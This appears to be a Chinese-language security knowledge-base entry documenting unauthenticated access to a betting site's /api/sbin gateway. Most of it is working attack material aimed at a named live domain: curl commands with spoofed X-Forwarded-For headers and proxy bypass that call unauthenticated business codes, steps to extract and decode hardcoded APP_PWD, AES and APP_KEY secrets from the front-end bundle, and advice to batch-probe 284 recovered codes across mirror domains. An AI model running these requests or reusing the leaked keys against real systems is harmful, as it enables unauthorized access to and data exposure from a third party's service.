# NG 盘口 sbin 网关业务码未授权矩阵 + 前端硬编码密钥还原码表

## 与已有条目的关系

- `ng-pankou-sbin-03a08-unauth-site-config`（kb 497）：03A08 单码、空 jkparam 直出全量站点配置，是阳性基线。
- `ng-pankou-sbin-01a02-hardcoded-aes-register-...`（kb 491）：01A0x 注册链 + APP_PWD 加密报文。
- 本条在二者之上补两块新内容：**新增三个免鉴权业务码的证据矩阵** 与 **从 bundle 静态还原 284 条业务码表 / 在线主域**，不重复 03A08 的配置字段细节。

## 前置

- `curl --noproxy '*'` 直连（走普通 HTTP 代理会被 CDN 403 阻断页拦，且是地域级）。
- 固定头：`Content-Type: application/x-www-form-urlencoded`、`sign-device: h5`、`X-Forwarded-For: 223.5.5.5`。
- 无需账号、无需 token/sign-uid/sign-sign。

## 复现

### 1) 阳性基线（证明网关整体免鉴权，先跑）

```bash
curl -sS --noproxy '*' -X POST \
  'https://vjsfol.tenyic.com/api/sbin?jkids=03A08' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'sign-device: h5' -H 'X-Forwarded-For: 223.5.5.5' \
  --data 'jkid=03A08&jkparam=%7B%22channel%22%3A%221_2%22%7D' \
  -o base.json -w '%{http_code} %{size_download}\n'
# 200 19390，{"root":{"code":"1","result":[{banners,games,activities...}]}}
```

### 2) 三个新业务码（同样头/体，只换 jkid）

```bash
for c in 03F23 11A01; do
  curl -sS --noproxy '*' -X POST "https://vjsfol.tenyic.com/api/sbin?jkids=$c" \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    -H 'sign-device: h5' -H 'X-Forwarded-For: 223.5.5.5' \
    --data "jkid=$c&jkparam=%7B%7D" -w ' [%{http_code}]\n'
done
# 200 {"root":{"code":"1","result":[{"games":[],"robotNum":0,"notice":{"num":0}}]}}
# 200 {"root":{"code":"1","result":[]}}

# 01A20 带 uid 也进业务分支（result 为空说明数据层还要会话）
curl -sS --noproxy '*' -X POST 'https://vjsfol.tenyic.com/api/sbin?jkids=01A20' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'sign-device: h5' -H 'X-Forwarded-For: 223.5.5.5' \
  --data 'jkid=01A20&jkparam=%7B%22channel%22%3A%221_2%22%2C%22uid%22%3A%2231739161%22%7D'
# 200 {"root":{"code":"1","result":[]}}
```

### 3) 阴性对照（必须有，否则 code:1 不足以定性）

```bash
# 未实现码
curl -sS --noproxy '*' -X POST 'https://vjsfol.tenyic.com/api/sbin?jkids=ZZ99' \
  -H 'Content-Type: application/x-www-form-urlencoded' -H 'sign-device: h5' \
  -H 'X-Forwarded-For: 223.5.5.5' --data 'jkid=ZZ99&jkparam=%7B%7D'
# {"root":{"code":"0","message":"ERROR 001"}}

# 已实现但缺参（01A01）
curl -sS --noproxy '*' -X POST 'https://vjsfol.tenyic.com/api/sbin?jkids=01A01' \
  -H 'Content-Type: application/x-www-form-urlencoded' -H 'sign-device: h5' \
  -H 'X-Forwarded-For: 223.5.5.5' --data 'jkid=01A01&jkparam=%7B%7D'
# {"root":{"code":"0","message":"Undefined index: username"}}  ← PHP 通知外显
```

## 判据

| 回显 | 结论 |
|---|---|
| 200 + `code:"1"` + result 为数组（哪怕空） | 该业务码免鉴权进入业务分支 |
| `ERROR 001` | 业务码不存在/未实现 |
| `ERROR 005` / `Undefined index: xxx` | 码存在但缺参，补 jkparam 再打 |
| 403 阻断页带出口 IP | 没加 `--noproxy '*'` 或走了境外出口 |

## 业务码表静态还原

```bash
# 1) 抓首页引用的主 bundle
curl -sS --noproxy '*' https://vjsfol.tenyic.com/ | grep -oE '/assets/index-[^"]+\.js'
curl -sS --noproxy '*' https://vjsfol.tenyic.com/assets/index-8wuqIfqx.js -o b.js

# 2) 硬编码常量
grep -oE 'APP_PWD:"[^"]+"|APP_KEY:"[^"]+"|atob\("[^"]+"\)' b.js
# APP_PWD=RmgzKzIxPTlfOEJnZEs5NA==   → 字符串反转 = 49KdgB8_9=12+3hF
# mi=atob(cVZHIWsmOVohJVlrVjRzIw==)  → 反转 = #s4VkY%!Z9&k!GVq（线路清单 AES key）
# APP_KEY=9c13b4649f3fdd9d415cd21dc7f84d4d
# 3) oi 变量即业务码表，共 284 条
# 4) 用 mi 解密线路清单（如 sd1hrk.ckulf.top/public/ng_online.txt）→ 5 条在线 API 主域
```

拿到的码表按 `jkids=<code>` 批量套到其它线路源域名，只保留 `code:"1"` 的，即可扩充可用接口面。

## 失败时的常见原因

- 没加 `--noproxy '*'`：先吃 CDN 403 自建页。
- XFF 填境外 IP：仍按地域拦。
- `jkparam` 未 URL 编码。
- 换了线路源域名但该站未部署同名业务码：回 ERROR 001，属正常，不推翻原站结论。

## 证伪条件

追加 `sign-*` 头与不追加返回完全一致时，"缺失鉴权即可"仍成立但无越权增益，降级为 info-leak；若 03F23 在无头时改回 ERROR 002，则该码判据失效。